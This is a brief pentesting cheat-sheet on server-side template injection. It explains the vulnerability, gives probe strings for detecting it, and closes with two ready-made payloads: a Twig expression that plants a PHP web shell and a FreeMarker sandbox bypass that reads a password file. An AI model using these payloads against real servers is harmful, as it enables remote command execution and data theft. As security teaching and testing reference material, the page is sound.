# Template Injection

## Server-Side Template Injection (SSTI)

**Server-side template injection  (SSTI)** vulnerabilities arise when user input is concatenated into templates rather than being passed in as data. 

**SSTI** can occur in two contexts:

- **Plaintext Context**: input is reflected in the resulting HTML generated from the template. Example: `render('Hello ' + input)`
- **Code Context**: input is reflected in a template expression. Example: `engine.render("Hello {{"+input+"}}", data)`


To detect SSTI:

- Try fuzzing the template by injecting a sequence of special characters commonly used in template expressions, such as `${{<%[%'"}}%\` to detect if a template engine is being used. If an exception is raised, this indicates that the injected template syntax is potentially being interpreted by the server in some way.
- Test if input is reflected in Plaintext Context: try at least these `${7*7}`, `#{7*7}`, `[=3*3]`, `<%= 7 * 7 %>`, `{{7*'7'}}` 
- Test if input is reflected in Code Context: send `7*7` or try breaking the code context, es: `7*7}}<tag>`

Identify the template engine in use:

![ssti-template-engine-identification](../images/web/web-cheatsheet/ssti-template-engine-identification.png)

**Many template engines expose a "self" or "environment" object of some kind, which acts like a namespace containing all objects, methods, and attributes that are supported by the template engine. If such an object exists, you can potentially use it to generate a list of objects that are in scope.**

Useful resources:

- https://portswigger.net/research/server-side-template-injection

## Bypasses

Twig SSTI - invoking function with two parameters:

```php
// {{ {'param2':'param1'}|map('function')|join }}
{{ {'<?php system($_POST["cmd"]);?>':'shell.php'}|map('file_put_contents')|join }}
```

FreeMarker sandbox bypass (path traversal):

```java
${product.getClass().getProtectionDomain().getCodeSource().getLocation().toURI().resolve('/home/carlos/my_password.txt').toURL().openStream().readAllBytes()?join(" ")}
```
